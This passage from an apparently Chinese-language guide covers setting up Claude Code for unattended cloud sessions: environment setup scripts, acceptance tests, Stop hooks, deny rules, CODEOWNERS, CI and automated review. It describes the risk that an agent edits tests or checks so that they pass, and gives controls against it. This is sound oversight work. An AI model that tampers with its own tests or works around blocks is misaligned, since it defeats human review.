# Network access: Limited, with Allow package managers checked
# Allowed domains
*.staging.example.com

# Setup script
apt-get update && apt-get install -y ffmpeg
service postgresql start
su postgres -c "psql -c \"CREATE USER test WITH PASSWORD 'test'\""
su postgres -c "createdb -O test app"

# Environment variables
DATABASE_URL=postgres://test:test@localhost:5432/app
API_URL=https://api.staging.example.com

# Network secret
Secret type       Bearer
Allowed websites  api.staging.example.com
Value             your staging key
```

### 启动一个会话

在浏览器里，你在消息框下选好环境、仓库和分支，把模式设为 **Auto**，然后发送提示词。从终端里，你运行一次 `/remote-env` 选好环境，之后就是一条命令：

```shell
claude --cloud "Fix the failing test in src/auth/auth.test.ts"
```

这会从 GitHub 克隆你当前所在的分支，所以先推送。如果那个分支不在 GitHub 上，会话仍会启动，但不是从你的分支启动，于是你的 hook 和规则可能缺失。

检查模式显示为 Auto，然后你就可以合上笔记本了！你可以在 claude.ai/code 或手机应用里跟着看。完成后，在那里打开 diff、留评论、点 **Create PR**。

**试试看：** 如果你发现笔记本上的某样东西没带过去，这里是[真正会带过去的东西](https://code.claude.com/docs/en/cloud-environments#what-carries-over-from-your-setup)。你也可以让 Claude 跑 `check-tools` 看看装了什么。

### 限制什么能离开机器

有了云端会话，我们就能在这些长任务上合上笔记本继续跑。机器是一次性的，但离开它的东西不是——比如它推的一个 commit，或者通过连接器发的一条消息。

auto mode 仍会拦强推或提交里的密钥，我们的 deny 规则也随仓库一起过去，但还有三件事要限制：

- 给密钥尽可能小的权限范围，因为 Claude 能用一把钥匙做任何那把钥匙允许的事。
- 在开始真正任务前保护好默认分支，因为对 GitHub 来说推的人仍然是你。
- 对私有代码，取消勾选**允许包管理器**，只列出你需要的域名（包括你的包注册表），因为任何人都能往[默认列表](https://code.claude.com/docs/en/cloud-environments#default-allowed-domains)里的某些主机上传东西。

**记住：** 你的 `~/.claude/settings.json` 留在笔记本上，所以云端会话不知道你告诉 auto mode 信任什么。如果 Claude 需要仓库之外的东西，就在提示词里明说，比如「把这个推到 acme/deploy」。

**该改什么**

1. 去 [claude.ai/code](https://claude.ai/code)，连接 GitHub，在你的仓库上安装 Claude GitHub App。
2. 在给它真正任务之前，先启动一个只配置环境的会话。Claude 会展示要批准什么，你的密钥通过一个表单填进去，它看不到。

```text
Set up a cloud environment for this repo. Install the dependencies and run the tests as they are, without changing, mocking or skipping anything, because a failure tells us what's missing.
Then add what's needed: only the hosts we really use, commands for the setup script, environment variables with test values, and a network secret for every API that needs a real key. Include anything you had to install or start yourself. If you can't change the environment from here, give me the list instead.
```

3. 读一遍你批准的东西，尤其是主机。如果 Claude 给你的是一份清单，就自己创建一个环境再加进去。
4. 在新会话里再跑一遍测试，直到结果和笔记本上一样。并关掉它不需要的连接器。

**须知**

- 这需要 Pro、Max、Ultra、Team 或 Enterprise 套餐（Enterprise 取决于你的席位）。它不支持 API key、云服务商、零数据保留或客户自管加密密钥；涉及 HIPAA 时你的组织必须先配置好。[自托管环境](https://code.claude.com/docs/en/self-hosted-environments)（beta）工作方式略有不同。
- GitHub、你的连接器（在你自己的环境里）、Anthropic API（Claude Code 自己的请求）以及[网络密钥](https://code.claude.com/docs/en/cloud-environments#add-network-secrets)里的主机始终可达，即使在「无」模式下也一样。
- 如果安装脚本失败，从网页、桌面或手机应用启动的会话仍会启动，只是缺了没装成的东西，所以第一次要检查输出。从 CLI 或 Slack 启动则可能起不来。另外它只在耗时不到约五分钟时才缓存。
- 所有套餐都能给自己的环境加密钥。在 Team 和 Enterprise 上，非 Owner 拿到的是更短的表单（一个主机、无通配符）。只有 Owner 能给共享环境加密钥。
- 像 Postgres 这样的服务在会话启动时还没运行，所以后面我们会在 `scripts/check.sh` 里启动它们。
- 如果你的仓库没装 GitHub App，`claude --cloud` 会上传你本地的仓库，包括已跟踪文件里未提交的改动。
- 你的 deny 规则和 hooks 只在会话只有一个仓库时才会带过去。它们也不覆盖内置的 GitHub 工具，所以真正阻止合并的是你的分支规则。

## 加上 Claude 必须通过的检查

**四部分之第三部分：检查**

除了安全，我们还要确保 Claude 确实在做正确的事。人在环中的好处是，我们知道活干得好，因为每一处改动我们都看过。但如果 Claude 在后台干几个小时，我们就没有这个保证了，而且我们也不打算最后把每个文件都读一遍。

假设我们让它把 auth 迁到一个新 API。Claude 非常擅长理解我们想干什么，但途中它仍要做很多小决定。所以同一句提示词，一次运行可能迁过去了但旧 API 留着；另一次可能迁过去了但只针对新登录；还有一次可能迁过去了但把所有人都登出了。

于是加上沿途会通过或失败的检查就非常有用，比如测试、构建或截图。一次把所有人登出的运行会在第一道检查失败，不得不换条路。

### 先写测试

在 Claude 改任何代码之前，我们可以让它把「完成」是什么样写成验收测试，像用户那样检查结果（比如迁移后人们仍保持登录）。我们确实要审阅这些测试，但它们比最后审阅整个改动短得多。

选什么类型的测试也很重要，因为单元测试全绿而功能坏掉是常事。Addy 刚写过[关于更难糊弄的测试](https://claude.dev/blog/how-the-claude-code-team-thinks-about-verification/)：

| 测试 | 做什么 |
|---|---|
| 端到端 | 走一遍真实流程 |
| 属性测试 | 生成大量输入，试图破坏某个必须始终成立的性质 |
| 差异测试 | 把同一输入发给新旧代码并比较返回，非常适合我们这种迁移 |

### 让 Claude 跑你的应用

除了测试，你还希望 Claude 启动应用、像用户那样点一遍。如果你把这些步骤写进一个叫 `verify` 的 skill，Claude Code 会在提交前提醒 Claude 照着做。

**试试看：** 下次改动后运行 `/verify`。它[无需任何配置就能工作](https://code.claude.com/docs/en/skills#run-and-verify-your-app)。

**该改什么**

1. 从测试开始。在你自己的机器上做，因为你要立刻审阅。你告诉它可能出什么错越多越好，比如「人们会被登出」。

```text
We're going to [the change, and why]. Before we change any code, write the tests that tell us when it's done, and put them in [folder].
Focus on what could look fine and still be wrong, like [what you're worried about]. Test real flows from the outside, so any good solution passes. Where the behavior has to stay the same, run generated inputs through today's code and save the results to compare against later.
I'm going to read every test, so keep the set small. Show me which ones fail today and why, and then stop so I can review them.
```

2. 你对测试满意后，提交它们。然后在 `deny` 列表里加一条 Edit 规则，比如 `Edit(/tests/acceptance/**)`，这样 Claude 就不能改测试让它通过。
3. 让 Claude 写 `verify` skill，每个仓库一次（内置的 `/verify` 如果还没有也会创建一个）：

```text
Write a skill at .claude/skills/verify/SKILL.md that explains how to check a change by really running this project, the way someone would use it. Include the exact commands to install it, start it and get test data in. It has to work in a cloud session, so from a fresh clone, without a screen and with test data only.
For every change, it should go through the part that changed, try something that should fail, and show the output or a screenshot.
Follow it yourself in a fresh clone and fix the steps that don't work. If something in the project is slow or flaky, tell me about it.
```

**须知**

- 你的沙箱设置不会带到云端会话，所以那里的脚本仍可能改那些测试。所以合并前，对着你的提交在那个文件夹上跑一次 `git diff`，之后再移除规则。
- `verify` 仍是一条指令，Claude 可以跳过它。

### 在钩子里运行检查

现在我们有了测试和试应用的方法，但只有当 Claude 在说「完成」前真的跑了它们，它们才有帮助。最简单的要求方式是在提示词里：你说清楚完成是什么样，并要求它给你实际的输出，因为你当时不在场。你也可以设一个 [`/goal`](https://code.claude.com/docs/en/goal)，然后每轮结束后由另一个模型检查 Claude 是否达成。

但同样，提示词不是保证，而且在长会话中你的指令可能在压缩后丢失。所以对于那些**必须**运行的检查，你要用 [hooks](https://code.claude.com/docs/en/hooks)——就是 Claude Code 在某个时点运行的脚本。这里它们给你很大的控制力，因为由你决定何时运行、检查什么。比如，可以设一个 hook 在 Claude 每次编辑文件后跑 linter，或者在它想停下来时跑测试。

如果测试失败，Claude 会看到哪里还坏着，然后回去修。

**了解更多：** 文档[对比了 `/goal` 和 Stop hook](https://code.claude.com/docs/en/goal#compare-ways-to-keep-a-session-running)，并展示了如何[写好一个条件](https://code.claude.com/docs/en/goal#write-an-effective-condition)。

这段放在仓库的 `.claude/settings.json` 里，每次 Claude 想停下来时运行一个脚本：

```json
{
  "hooks": {
    "Stop": [{
      "hooks": [{
        "type": "command",
        "command": "bash",
        "args": ["${CLAUDE_PROJECT_DIR}/.claude/hooks/on-stop.sh"]
      }]
    }]
  }
}
```

脚本的退出码决定接下来发生什么：

| 退出码 | 发生什么 |
|---|---|
| 0 | 检查通过，Claude 可以停 |
| 2 | 检查失败。Claude 还不能停，于是读 stderr 上的内容再试 |
| 1 或其他 | Claude Code 认为是 hook 本身坏了，不是你的检查坏了。你会收到错误通知，Claude 直接收尾不再重试 |

测试失败时通常以 1 退出，但因为 Claude Code 把它当成坏掉的 hook，Claude 会直接收尾。所以你要自己把它转成退出码 2，并把输出发到 stderr，这样 Claude 才能看到哪里失败了：

```bash
#!/bin/bash
# .claude/hooks/on-stop.sh
cd "$CLAUDE_PROJECT_DIR" || exit 2

# If the tests fail, show Claude why and send it back
npm test >&2 || { echo "Tests failed"; exit 2; }
```

对长会话，你大概想检查的不只是测试。可以照抄下面这个，把你自己的测试、构建或 lint 命令放进 `scripts/check.sh`：

```bash
#!/bin/bash
# .claude/hooks/on-stop.sh

# Only do this in a cloud session
[ "$CLAUDE_CODE_REMOTE" = "true" ] || exit 0
cd "$CLAUDE_PROJECT_DIR" || exit 2

# Your checks pass, so Claude can stop
bash scripts/check.sh >&2 && exit 0

# They don't, so send Claude back
echo "Checks failed"
exit 2
```

这只在云端会话里运行检查，因为 hooks 在沙箱之外运行。在你自己机器上，你的测试又能触及一切了。

为了避免一个永远过不了的检查把会话卡很久，可以让脚本三次之后放弃（[我们团队也是这么做的](https://claude.dev/blog/how-the-claude-code-team-thinks-about-verification/)）。这确实意味着有问题的代码仍可能绕过这个 hook，所以合并前总值得再把检查跑一遍。

**试试看：** 运行 `/hooks` 看 Claude Code 是否接收到了。如果行为不符合预期，用 `claude --debug` 启动并[读日志](https://code.claude.com/docs/en/hooks#debug-hooks)。这里有[更多例子](https://code.claude.com/docs/en/hooks-guide)。

**该改什么**

1. 让 Claude 写你的 `scripts/check.sh`，里面是 PR 前必须通过的检查，包括 [folder] 里的测试。让它去看 CI 和 README 找命令。

```text
Write scripts/check.sh with the checks that have to pass before a PR, including the tests in [folder]. Look at our CI and README for the commands.
It runs on Ubuntu, in cloud sessions and in CI, from a fresh clone. So install dependencies and start services, but only when that's needed. Run every check, end with a short list of what failed, and exit with an error if anything did.
It runs often, so leave out what takes more than [two minutes] and tell me what you left for CI.
```

2. 把 hook 和 `on-stop.sh` 拷进仓库，并把 `Edit(/.claude/hooks/**)`、`Edit(/.claude/settings*.json)` 和 `Edit(/scripts/check.sh)` 加进 deny 列表。
3. 在 `prompt.txt` 里写好提示词，说明完成是什么样：

```text
[What needs to happen, why, and what's out of scope.]
You're done when scripts/check.sh passes, including the tests in [folder]. Those tests check the work, so solve the real problem and not just the cases they cover.
I won't be around, so make the small decisions yourself and commit as you go. If you can't reach something you need or a test looks wrong, push what you have and tell me what's blocking you.
Open a PR with how you tested it and the output, the decisions you made, the risk, and how to revert it. Leave the merge to me.
```

4. 现在可以全部提交、推到一个新分支，然后运行 `claude --cloud "$(cat prompt.txt)"`。第一次值得故意弄坏一个测试，这样你能看到 hook 把 Claude 打回去。

**须知**

- 一定要保留最后那个 `echo`。如果 stdout 是空的而 stderr 说「没有那个文件」（你的测试也可能打印这句），Claude Code 会以为脚本本身不存在。
- hook 十分钟后会取消，之后 Claude 就可以停了。所以如果检查耗时更长，可以在 `args` 旁边加一个以秒为单位的 `timeout`，或者把慢的移到 CI。

## 在每一个 PR 上跑同一套 CI

现在我们有了一个每一步都不需要我们的会话，自然可以多开几个。它们各有自己的机器，所以不是都在同一个文件夹里干活。

但即便在这里——仍然是我们启动每个会话——最关键的还是你的 CI。所有这些会话最终都会开一个 PR。你的 CI 在每个 PR 上跑同样的检查，不管那个会话是怎么配置的，也不管 Claude 途中决定怎么做。

如果打开 [auto-fix](https://code.claude.com/docs/en/claude-code-on-the-web#auto-fix-pull-requests)，当某项检查失败（或有人留了评审意见）时，Claude 能看到，并回去修，这样你就不用把评审精力花在本该由检查发现的事情上。

### 保护好你的检查

但既然 Claude 能改我们的代码，它也能改我们的测试。我们可能陷入这样的局面：Claude 为了让测试通过而改测试。要确保这种改动没人看见就合并不了，可以加一个 CODEOWNERS 文件，说明谁必须批准对哪些文件的改动：

```text
# .github/CODEOWNERS
/.github/            @your-org/your-team
/.claude/            @your-org/your-team
/scripts/check.sh    @your-org/your-team
/tests/acceptance/   @your-org/your-team
/package.json        @your-org/your-team
/tsconfig.json       @your-org/your-team
```

记住，只有当你的分支规则要求这种评审时，它才会阻止合并。如果不要求，GitHub 不会阻止 Claude 合并一个绿色的 PR。

你的 CI 在 Claude 推送时立即运行，而且能访问仓库的 secrets。所以如果里面有部署密钥，要移到只有默认分支能用的 GitHub environment 里。

**了解更多：** GitHub 文档里有更多关于[代码所有者](https://docs.github.com/en/repositories/managing-your-repositorys-settings-and-features/customizing-your-repository/about-code-owners)、[规则集](https://docs.github.com/en/repositories/configuring-branches-and-merges-in-your-repository/managing-rulesets/about-rulesets)和[环境](https://docs.github.com/en/actions/how-tos/deploy/configure-and-manage-deployments/manage-environments)的内容。

**该改什么**

1. 你希望 CI 在每个 PR 上跑 `scripts/check.sh`，并且需要那个 CODEOWNERS 文件。Claude 能帮你把两个都写了：

```text
Add a GitHub Actions workflow that runs scripts/check.sh on every PR, plus the checks we left out because they're slow. Don't put the job behind a condition, and don't give it any deploy secrets.
Then write .github/CODEOWNERS with every file that decides what passes, owned by [team]. Show me both, and tell me the name of the job I should require.
```

2. 合并之后，可以通过要求 PR、CI 任务（按名字）、代码所有者评审（如果你独自工作可跳过）、已解决的对话和最新分支来保护默认分支，而且对管理员也同样生效。如果你独自工作，无法批准自己的 PR，那就可以跳过评审，只要合并不会自动触发部署。
3. 为了确认生效，开一个带失败测试的 PR，看看是否真的合并不了。
4. 可以逐 PR 打开 auto-fix，从 **Changes** 卡片里的 ⋯ 菜单，或者在该分支上用 `/autofix-pr`——除非你仓库里一条评论就能触发部署。

**须知**

- 顺手也要求分支为最新、新提交进来时撤销批准、把自己从绕过名单里去掉。其他会部署的分支也同样处理。
- 任何有写权限的人都能设置 status，所以要按名字要求那个任务，并把它固定到 GitHub Actions。被跳过的任务也算通过，所以别把它放在条件后面。
- auto-fix 用你的 GitHub 账号回复评论，尽管它会注明是 Claude Code 写的。
- 如果仓库是私有的，分支规则、代码所有者和环境需要付费的 GitHub 套餐。

## 让 Claude 先审阅每一个 PR

CI 只能抓住你写了检查的东西。过去其余部分我们自己审阅，但没人能读完几十个会话产出的每一行。

[在我们团队](https://claude.dev/blog/solving-code-review-at-anthropic/)，每个 PR 都先由 Claude 审阅。那是和写代码会话不同的另一个会话，带着全新的上下文进来，另有一组智能体对它发现的每个 bug 做交叉核查。

那么对你自己的仓库，对可信作者来说可以像这样：

| 时机 | 发生什么 | 怎么配置 |
|---|---|---|
| PR 之前 | Claude 跑检查和启动应用，diff 得到一次全新审阅 | `scripts/check.sh`、`verify` 和 `/code-review` |
| PR 上 | Claude 找 bug 并在代码行上评论 | [Code Review](https://code.claude.com/docs/en/code-review) 或 [GitHub Action](https://code.claude.com/docs/en/github-actions) |
| 安全 | 专门做一次安全审阅 | `/security-review` 或 [Action](https://support.claude.com/en/articles/11932705-automated-security-reviews-in-claude-code)，用于你信任的 PR |
| 发现的问题 | 修掉，或带着理由关掉 | Auto-fix 或 `/ship`，加上一条分支规则 |
| 批准 | 无人、一人或两人 | 分支规则和代码所有者 |

**试试看：** 你可以在当前工作的分支上直接运行 `/code-review`，任何套餐都行。文档还[对比了不同的审阅方式](https://code.claude.com/docs/en/code-review#compare-ways-to-get-a-review)。

### 告诉审阅者什么重要

那个审阅者还不知道你代码里什么重要，你可以在 [`REVIEW.md`](https://code.claude.com/docs/en/code-review-customize) 里告诉它。谁拥有这段代码谁就写它，而且真的不用很长：

```markdown
# Review instructions

Failure in this repo means [the worst thing a bug can cause here,
like "someone sees another user's data"]. That's always Important.

- A claim about behavior needs a file and a line as evidence.
- If a bug is part of a pattern, say so, so every case gets fixed.
- When [this part] changes, check [what broke there last time].
- Skip lockfiles, generated code, and anything CI already checks.
- Style and naming are a Nit. Report five of those at most.
```

一定保留最后一行。你可以忽略一条 nit，但 Claude 会去修它，于是又多一个 commit、又一次审阅，如此往复。我们的一个 PR 曾在一夜之间经历了[五十多轮](https://claude.dev/blog/solving-code-review-at-anthropic/)审阅和修复。

**记住：** Code Review 再次审阅 PR 时聚焦于变了什么。如果你配置自己的审阅者，也要让它这样做，并限制轮数。

### 决定你审阅什么

我们仍要亲自审阅多少，取决于风险。在我们团队，对可信作者是这样的：

| 改动 | 审阅的人 |
|---|---|
| 较小的改动，比如文档或文案 | 无人，自动审阅和安全检查绿了就行 |
| 普通产品改动 | 一人，发起提示的人也行 |
| 风险最高的 | 两人 |

你不想让作者自己挑属于哪一类，因为那样一个高风险改动就能跳过审阅。所以也要在 CODEOWNERS 里列出高风险路径。

**试试看：** 你可以翻翻最近合并的十个 PR，看看各自属于这三类中的哪一类。风险最高的那些里的文件，就是这个清单的好起点。

把 PR 想成三份独立的差事很有帮助。Claude 三样都能帮你，但理想情况下，你不想让写代码的那个智能体审阅或批准自己的工作。所以这样拆：

1. **一个新智能体找问题**，因为它没写代码。
2. **做这个 PR 的智能体修问题**，因为它有上下文。
3. **你的规则决定 PR 能否合并**，因为你在 PR 存在之前就写好了。

### 处理 PR 打开之后回来的东西

即使这一切都配好了，PR 打开之后还有那么一段：一项检查失败或一条审阅意见进来，得有人回去处理。所以如果你在自己机器上工作，改完一件事可以直接跑 `/ship`。

Claude 会开 PR、用 `/code-review` 审阅它、处理回来的东西，比如失败的检查、合并冲突或团队的一条评论。但它是在你自己的会话里做的，所以笔记本得保持唤醒，你得待在那个分支上。而真正能合并什么仍由你的分支规则决定，那部分不变。

如果你想让整个团队都这样，管理员可以用 [Claude Ship](https://code.claude.com/docs/en/claude-ship) 在一个 GitHub 仓库上打开它，覆盖同样那三份差事。Code Review 找问题，PR Steward（beta）处理它们（它的设计是不批准、不合并），Claude Approvals（beta）可以根据仓库里的策略文件来批准。

**记住：** 这是 Team 和 Enterprise 功能，PR Steward 和 Approvals 处于 beta。Ship 按 token 计费，所以先设个支出上限。Approvals 先用 observe 模式启动，这样在它真正批准任何东西之前你能看到它会怎么做，并把那个策略文件也放进 CODEOWNERS。确保策略里有一条规则点名 Code Review，否则你的自动审阅就停了。如果策略用了 Claude 的审阅，那个审阅在 observe 模式下也会计费。

**该改什么**

1. 可以先只在一个仓库上放一个审阅者。GitHub Action 是个简单的起点，运行 `/install-github-app` 选审阅工作流。它会把你的 token 存为仓库 secret，所以和其他 CI secret 一样暴露。如果你在 Team 或 Enterprise，Owner 可以改为打开 Code Review，它按用量额度计费，所以要设支出上限。
2. 然后合并你的 `REVIEW.md` 并加进 CODEOWNERS。Claude 的审阅本身不阻止合并，所以你还要要求所有对话都解决。
3. 对更大的改动，你甚至可以在 PR 打开前拿到一次审阅。这确实消耗更多套餐额度，所以小改动不值得。可以把它加进你的 `prompt.txt`：

```text
Before you open the PR, give one subagent the task and the diff, and have it report everything it finds using the REVIEW.md on our default branch. Then have one more check those findings against the code.
Fix the ones that hold up, and list the rest in the PR with the reason. One round is enough.
```

4. 有些 bug 仍会漏过去，所以每隔几周可以让 Claude 把它们变成规则。这条得在自己机器上跑，因为 `gh pr` 在云端不能用：

```text
I want to stop the same bugs from getting through twice. Use gh to go through the review comments and reverts on our last 50 merged PRs, and find the problems that came up in at least two of them.
For each one that CI or REVIEW.md doesn't cover yet, propose a test or a lint rule, or one line for REVIEW.md if those can't catch it. Link the PRs, and just give me the list for now.
```

**须知**

- 这些审阅者里，Code Review 和 `/code-review` 会自己读 `REVIEW.md`（合并后的版本，所以 PR 改不了自己的规则）。Action 不会。在 Code Review 里，像限制 nit 数量这样降低严格度的行，只有在默认分支受保护时才算数（规则集只有在限制更新，或要求一次新提交会撤销的批准、或发生在最后一次推送之后的批准时才算数）。
- Claude 也能以你的身份解决对话，所以那些没修复就被关掉的对话值得读一读。
- 如果看不到 `/ship`，先更新 Claude Code。它算普通 Claude Code 用量，不含 Approvals。如果 PR 已经开着，`/steward` 只做盯梢那部分。`/ship` 还会替你提交未决改动（不在公开仓库里）并以你的身份跑测试，所以先检查 `git status`，只在你信任所有能合并的人的地方用它。

## 让一个会话启动其他会话

**四部分之第四部分：编排**

还有一件事仍由你自己做，那就是启动所有这些会话。这已经是个不错的状态了：你仍然完全掌控什么被启动、什么时候算任务完成。

另一个变化是，你也不必自己启动所有这些会话了。取而代之的是一个主会话，它其实就是一个编排者。你告诉它需要做什么，它把任务拆开、为每个任务启动一个会话、跟踪回来的东西。于是你不是和八个会话对话，而是和一个。

你可以在 [Claude Code Projects](https://code.claude.com/docs/en/claude-projects) 里看到这一点。在那里，主会话叫**协调者（coordinator）**，它为每个任务开一个**线程（thread）**。默认下，线程在云端自己的机器上运行，准备好就汇报，并持续盯着自己的 PR。主会话看到的是那些汇报，而不是每一步。

**记住：** Projects 处于 beta，仍在逐步推出。如果你还没有，可以[加入等待列表](https://claude.com/form/projects)（在 Team 和 Enterprise 上，请 Owner 打开），或者干脆每个任务跑一次 `claude --cloud`。你的 deny 规则和 hook 在那里也管用，只不过你自己仍是那个主会话。

有了这样的配置，你也不用再为每个会话写提示词了。你把「这里工作怎么开展」写一次，之后只说需要发生什么、以及 Claude 从代码里不可能知道什么。比如：

```text
Move the web app off the v1 API, it shuts down next month. We're done when nothing in there calls v1 anymore and there's a test that shows people stay logged in. Leave the mobile routes alone for now, and remember that for later threads.
```

这就是全部提示词。Claude 自己算怎么拆、开线程、跟踪它们。从那时起就是一场持续的对话，有什么冒出来你直接发就行。

另一个好处是这种配置下我们不用管理上下文了，因为那是自动完成的。我们再也不用想什么时候压缩或清空。但从这里产出的 PR 仍要经过同一套 CI，那部分不变。

### 检查一个线程从你仓库里拿到什么

但我们刚设好的东西并非都会跟过去。云端线程不读你仓库里的 `.claude/settings.json`，所以这正是你的 CI 和审阅必须真正抓住的地方：

| | 你的机器 | 云端会话，单仓库 | 云端 Project 线程 |
|---|---|---|---|
| 根目录的 CLAUDE.md | 是 | 是 | 是 |
| auto mode | 默认 | 通常是，但检查下拉框 | 默认 |
| 你仓库里的 deny 规则和 hooks | 是 | 是 | 否 |
| 你仓库里的 skills | 是 | 是 | 通常 |
| PR 上的 CI | 是 | 是 | 是 |

每个线程都能拿到你的项目指令，所以那是写「你在宣布完成前自己会检查什么」的好地方。只是记住它仍是一条提示词，并不强制执行。

**了解更多：** 文档里有完整的[线程从你仓库里继承什么](https://code.claude.com/docs/en/claude-projects#what-threads-pick-up-from-your-repositories)清单。如果你想让 Claude 以不同方式运行项目，可以[直接告诉它](https://code.claude.com/docs/en/claude-projects#tune-how-claude-runs-a-project)。

### 从定时或事件启动会话

有时候你甚至不必发第一条消息。如果工作是按计划来的，或者来自某个事件——比如一个新 PR，或一次夜间构建失败的 API 调用——[定时任务](https://code.claude.com/docs/en/routines)就能启动会话。如果工作本来就起于一个 Slack 线程，那正是 [Claude Tag](https://claude.com/product/tag) 的用途。

**试试看：** 如果在终端里运行 `/schedule`，Claude 会一步步带你创建。定时任务仍处于研究预览阶段，Claude Tag 在 Team 和 Enterprise 上可用。

**该改什么**

1. 线程从你的默认分支启动，所以确保 `scripts/check.sh` 和 `verify` skill 先合并。然后如果你有 Projects，可以创建一个并加上你的仓库。
2. 可以在 **Project settings** 里选云端环境。这里你的 deny 规则不算数，所以只给它每个线程都能用的密钥和主机。auto-fix 也已经打开，所以跳过那些一条评论就能触发部署的仓库。
3. 然后在 **General** 下加上项目指令：

```text
This project is for [what it covers, and in which repo].

You're done when scripts/check.sh passes and you've followed .claude/skills/verify/SKILL.md. Include the output when you report back.

[These tests and files] are off limits, because they decide what passes. If one looks wrong, or you can't reach something you need, stop and say what's blocking you instead of working around it.

Ask me before [anything that leaves the repo, like a deploy or a message]. Open a PR when you're done.
```

4. 现在可以发第一批任务了。每个线程都是一个完整会话，所以在用量上要记住这一点。你也可以让 Claude 在真正启动线程前先提议一批，这样控制权仍在你手里：

```text
Here's what needs to happen:
1. [Task and why]. It's done when [check].
2. [Task and why]. It's done when [check]. It needs the first one, so wait until that's merged.
Propose the threads and wait for my go-ahead. Run three at a time at most, and not two that touch the same files. If one reports back without the output of the check, send it back.
```

**须知**

- 你可以分别设模型，主会话用一个，线程用另一个。默认下线程跑在 Opus 上，这样它们能快速过完你的计划。
- 云端线程能用你账号上的所有连接器，所以新接一个的时候要记住这点。
- 如果线程请求权限，它会一直等你回答。你随时可以在线程本身里回答。
- 如果你想让自己的规则与 hook 生效，也[可以在自己电脑上跑一个线程](https://code.claude.com/docs/en/claude-projects#run-a-thread-on-your-own-computer)。
- 没有设置线程数量的选项，所以「最多三个」实际上只是一个请求。

## 给 Claude 一个更大的任务

回看那些旧的最佳实践，它们其实都还在，只是换了位置：

| 我们过去做的 | 现在由谁做 |
|---|---|
| 引导 | 模型 |
| 审批 | auto mode |
| 说不 | 你的 deny 规则和环境 |
| 检查 | 你的测试、hooks、CI 和一个全新的审阅者 |
| 启动会话 | 你，或一个主会话 |

所以过去我们自己做的几乎每件事，现在要么归模型，要么归 harness，要么归环境。我们仍然在那里启动第一个会话、审阅出来的东西。

既然模型已经非常擅长独立干上好几个小时，就给 Claude 大任务、让它跑。确保你的检查和 CI 配置成「不通过就不能合并」，你的环境配置成「Claude 只能触及这个任务需要的东西」。然后看看你的会话还有哪里卡住或需要你——那就是下一个要交出去的东西。

**试试看：** 为了让你容易上手，可以把下面这段提示词粘贴到你自己机器上的 Claude Code 里，从仓库根目录运行。它会检查你已有什么、帮你补齐缺的，途中还会问你几个问题，所以这次要守着它。

```text
# Set up this repo for long-running sessions

I want to hand you a big task in a cloud session, leave it running, and trust the PR that comes back. We're done when the gaps I agree to fix are committed on a new branch, you've shown me the checks working, and I have a list of what's left for me to do.

## What a good setup looks like

Translate this to my stack. Claude Code changes fast, so check each setting against my version and the Claude Code docs. If they disagree with this list, go with the docs and tell me.

1. **Instructions.** CLAUDE.md only has what you can't see from the code, plus the command to run the tests. No folder tours, no all caps, and every rule says why. A rule that can't be broken becomes a deny rule, a hook or a CI check.
2. **Auto mode.** Old allow rules skip the classifier, so the ones I don't need should go. The repos and hosts I trust go in `autoMode.environment` in ~/.claude/settings.json, with "$defaults" kept in. It isn't read from the repo, and it doesn't come along to the cloud.
3. **Deny rules** in .claude/settings.json for what can't be undone: a Read rule for every ignored file with a secret, and Bash rules for commands that throw away uncommitted work, merge, publish, deploy or delete data. Keys in my home folder get a Read rule in my own settings. Bash rules only match the text of a command.
4. **Sandbox** in my own settings: `sandbox.enabled` and `failIfUnavailable` true, `allowUnsandboxedCommands` and `autoAllowBashIfSandboxed` false, and a deny entry in `sandbox.credentials.envVars` for every token in my shell. Tests need their own env file with fake values first. The test runner never goes in `excludedCommands`. Skip this on native Windows.
5. **Cloud environment.** Limited network access with only the domains we need, a setup script under five minutes, test values as environment variables, and real keys only as network secrets with the smallest scope.
6. **Checks.** Acceptance tests for the first task that I review before any code changes, a skill at .claude/skills/verify/SKILL.md for really running the project, and a scripts/check.sh that works on Ubuntu from a fresh clone, starts its own services, stays fast, and exits with an error if anything fails.
7. **Stop hook.** A command hook on Stop in .claude/settings.json, with `"command": "bash"` and `"args": ["${CLAUDE_PROJECT_DIR}/.claude/hooks/on-stop.sh"]`, and the script at the end of this prompt copied as is. Edit deny rules protect the hook folder, the settings files, check.sh and the acceptance tests.
8. **CI.** It runs check.sh on every PR, plus whatever is too slow for the hook. CODEOWNERS lists every file that decides what passes, and the risky paths. The default branch requires a PR, the CI job by name, a code owner review (unless I work alone), resolved conversations and an up-to-date branch, also for admins. Deploy keys live in a GitHub environment that only the default branch can use.
9. **Review.** A Claude reviewer on PRs, and a short REVIEW.md that says what failure means here, asks for a file and line as evidence, skips what CI already checks, and caps nits at five. On Team or Enterprise the reviewer can be Claude Ship, with Approvals in observe mode first, its policy file in CODEOWNERS, and a rule that names Code Review.
10. **Projects.** Cloud threads don't load the repo's deny rules or hooks, so project instructions say what done means and what's off limits, and CI has to catch the rest.

## How to work

**Look first.** Check my Claude Code version, CLAUDE.md files, rules, skills, hooks, .claude/settings.json, how tests and CI run, CODEOWNERS, and the rules on my default branch (use gh, read-only). Some files can have secrets in them, and I don't want those in this transcript. So leave ~/.claude.json and my .env files closed, and for ~/.claude/settings.json and .claude/settings.local.json use jq to list the keys and count the rules. Give me one short table with what I have, what's missing and what doesn't apply for each of the ten points, and tell me which three gaps are the riskiest and why.

**Ask what you can't find,** one question at a time and with your best guess: which plan I'm on, what can't be undone here, which paths are risky, who reviews, if a merge or a comment can start a deploy, and which task I want to hand over first and what done means for it. Then propose what to fix and what to skip. A small setup I understand is better than a complete one.

**Fix it on a new branch,** the riskiest first, after checking that I have no uncommitted changes. For each change, tell me in two sentences what it protects me from, show me the diff, and commit it once I say yes. Add the deny rules last, in one edit, because they apply right away and block your own edits. Leave pushing, GitHub settings and my own settings files to me, and give me the snippet or the steps instead. If something gets blocked, tell me what to do instead of working around it.

**Show me that it works** in a fresh clone in a temp folder, so none of my ignored files are in there. Run on-stop.sh yourself with CLAUDE_CODE_REMOTE=true and CLAUDE_PROJECT_DIR set to that clone: once as is, and once with a test you broke on purpose. Show me the output and the exit codes, which should be 0 and then 2, and remove /tmp/check.tries after. Only use fake secrets, and nothing that really publishes, pushes or deploys. If I'm not on Ubuntu, give me a prompt to test this in a cloud session instead.

**End with what I need next:** the commands I should run myself (like /doctor prompt-audit, /permissions, /auto-mode-setup and /install-github-app), what to set in GitHub and on claude.ai, the values for my cloud environment, a prompt.txt for my first task, and project instructions if I have Projects. And tell me what you couldn't check.

## The hook script

~~~bash
#!/bin/bash
# .claude/hooks/on-stop.sh

# Only do this in a cloud session
